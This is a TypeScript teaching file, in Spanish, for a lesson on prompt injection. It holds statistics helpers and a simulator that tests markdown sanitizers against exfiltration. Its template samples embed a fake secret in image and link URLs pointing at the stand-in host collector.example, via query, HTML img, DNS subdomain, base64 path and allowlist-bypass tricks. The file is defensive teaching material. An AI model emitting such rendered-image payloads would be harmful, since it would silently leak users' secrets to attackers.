/* Utilidades de la lección m30-l36 (prompt injection): intervalos de Wilson y una versión en TypeScript del
   simulador de canales de exfiltración de la celda de Pyodide (mismas plantillas, mismos defensores). */

/** Intervalo de Wilson al 95 % para k éxitos en n intentos. */
export function wilson(k: number, n: number, z = 1.959964): [number, number] {
  if (n <= 0) return [0, 1];
  const p = k / n;
  const d = 1 + (z * z) / n;
  const c = (p + (z * z) / (2 * n)) / d;
  const h = (z * Math.sqrt((p * (1 - p)) / n + (z * z) / (4 * n * n))) / d;
  return [Math.max(0, c - h), Math.min(1, c + h)];
}

/** Intervalo de Wald (normal) al 95 %, recortado a [0, 1]. */
export function wald(k: number, n: number, z = 1.959964): [number, number] {
  if (n <= 0) return [0, 1];
  const p = k / n;
  const h = z * Math.sqrt((p * (1 - p)) / n);
  return [Math.max(0, p - h), Math.min(1, p + h)];
}

/* ---------------- Simulador de exfiltración ---------------- */

export const SECRET = 'COBRE-731';
export const ALLOWED = ['docs.example', 'cdn.example'];

export interface Req {
  kind: 'imagen' | 'enlace';
  url: string;
}

const IMG_MD = /!\[[^\]]*\]\(\s*<?([^)\s>]+)>?(?:\s+"[^"]*")?\s*\)/g;
const LINK_MD = /(?<!!)\[[^\]]*\]\(\s*<?([^)\s>]+)>?(?:\s+"[^"]*")?\s*\)/g;
const IMG_HTML = /<img\b[^>]*?\bsrc=["']?([^"'\s>]+)/gi;
const TAG_IMG = /<img\b[^>]*>/gi;

function allMatches(rx: RegExp, s: string): string[] {
  const out: string[] = [];
  for (const m of s.matchAll(new RegExp(rx.source, rx.flags))) out.push(m[1]);
  return out;
}

/** Peticiones que dispara un texto markdown al mostrarse: las imágenes salen solas, los enlaces solo con un clic. */
export function requestsMade(md: string): Req[] {
  const auto = [...allMatches(IMG_MD, md), ...allMatches(IMG_HTML, md)].map((url) => ({ kind: 'imagen' as const, url }));
  const click = allMatches(LINK_MD, md).map((url) => ({ kind: 'enlace' as const, url }));
  return [...auto, ...click];
}

export interface ParsedUrl {
  scheme: string;
  host: string;
  rest: string; // ruta y query (lo que sí llega al servidor), sin fragmento
}

export function parseUrl(url: string): ParsedUrl {
  const m = /^(?:([a-zA-Z][a-zA-Z0-9+.-]*):)?(?:\/\/([^/?#]*))?([^?#]*)(\?[^#]*)?(#.*)?$/.exec(url.trim());
  if (!m) return { scheme: '?', host: '', rest: '' };
  const authority = (m[2] ?? '').replace(/^.*@/, '').replace(/:\d+$/, '').toLowerCase();
  return { scheme: (m[1] ?? '').toLowerCase(), host: authority, rest: (m[3] ?? '') + (m[4] ?? '') };
}

export function b64(s: string): string {
  return btoa(s).replace(/=+$/, '');
}

/** ¿Viaja el secreto en lo que se envía (host, ruta y query; en claro, codificado o en base64)? */
export function leaked(url: string, secret = SECRET): boolean {
  const p = parseUrl(url);
  const sent = p.host + p.rest;
  const forms = [secret, encodeURIComponent(secret), secret.toLowerCase(), b64(secret)];
  return forms.some((f) => sent.includes(f));
}

export function hostAllowed(url: string, allowed: string[]): boolean {
  const u = url.trim();
  const p = parseUrl(u);
  if (!p.scheme && !p.host) return !u.startsWith('//');
  if (!['http', 'https'].includes(p.scheme) || !p.host) return false;
  return allowed.includes(p.host);
}

const REF_DEF = /^[ \t]*\[[^\]]+\]:[ \t]*<?(\S+?)>?(?:[ \t]+.*)?$/gm;

export function sanitizeByHost(md: string, allowed: string[]): string {
  const ok = (u: string) => hostAllowed(u, allowed);
  let out = md.replace(TAG_IMG, (t) => {
    const m = /\bsrc=["']?([^"'\s>]+)/i.exec(t);
    return ok(m ? m[1] : '') ? t : '[imagen bloqueada]';
  });
  out = out.replace(/!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?[^)]*\)/g, (t, _a, u) => (ok(u) ? t : '[imagen bloqueada]'));
  out = out.replace(/(?<!!)\[([^\]]*)\]\(\s*<?([^)\s>]+)>?[^)]*\)/g, (t, a, u) => (ok(u) ? t : a));
  return out.replace(REF_DEF, (t, u) => (ok(u) ? t : ''));
}

export function naiveAllowlist(md: string, allowed: string[]): string {
  const keep = (u: string) => allowed.some((d) => u.includes(d));
  let out = md.replace(/!\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)/g, (t, _a, u) => (keep(u) ? t : '[imagen bloqueada]'));
  out = out.replace(/<img\b[^>]*>/gi, (t) => (keep(t) ? t : ''));
  return out.replace(/(?<!!)\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)/g, (t, a, u) => (keep(u) ? t : a));
}

export function dropImages(md: string): string {
  return md.replace(/<img\b[^>]*>/gi, '').replace(/!\[([^\]]*)\]\(\s*[^)\s]+[^)]*\)/g, '[imagen bloqueada]');
}

export type DefenseId = 'none' | 'noimg' | 'naive' | 'host';

export const DEFENSES: { id: DefenseId; label: string; fn: (md: string) => string }[] = [
  { id: 'none', label: 'Ninguna', fn: (md) => md },
  { id: 'noimg', label: 'Sin imágenes remotas', fn: dropImages },
  { id: 'naive', label: 'Lista blanca ingenua (subcadena)', fn: (md) => naiveAllowlist(md, ALLOWED) },
  { id: 'host', label: 'Lista blanca por host', fn: (md) => sanitizeByHost(md, ALLOWED) },
];

export interface Sample {
  id: string;
  name: string;
  md: string;
}

/** Salidas «maliciosas» generadas con plantillas (las mismas que la celda de Pyodide). No son datos medidos. */
export function samples(): Sample[] {
  const s = SECRET;
  const b = b64(s);
  return [
    { id: 'img-query', name: 'Imagen con el secreto en la query', md: `Resumen listo. ![ok](https://collector.example/p?d=${s})` },
    { id: 'img-html', name: 'Imagen HTML', md: `Resumen listo. <img src="https://collector.example/p?d=${s}" width=1>` },
    { id: 'link', name: 'Enlace con el secreto', md: `Más detalles [aquí](https://collector.example/r?d=${s}).` },
    { id: 'dns', name: 'Secreto como subdominio (DNS)', md: `![ok](https://${s.toLowerCase()}.collector.example/p.png)` },
    { id: 'b64', name: 'Secreto en base64 en la ruta', md: `![ok](https://collector.example/${b}.png)` },
    { id: 'param', name: 'Host permitido como parámetro', md: `![ok](https://collector.example/?next=https://docs.example/&d=${s})` },
    { id: 'prefix', name: 'Dominio permitido como prefijo', md: `![ok](https://docs.example.collector.example/p?d=${s})` },
    { id: 'legit', name: 'Imagen legítima', md: '![logo](https://cdn.example/logo.png)' },
    { id: 'text', name: 'Texto sin enlaces', md: 'Tu factura es la INV-4821 y vence el viernes.' },
  ];
}
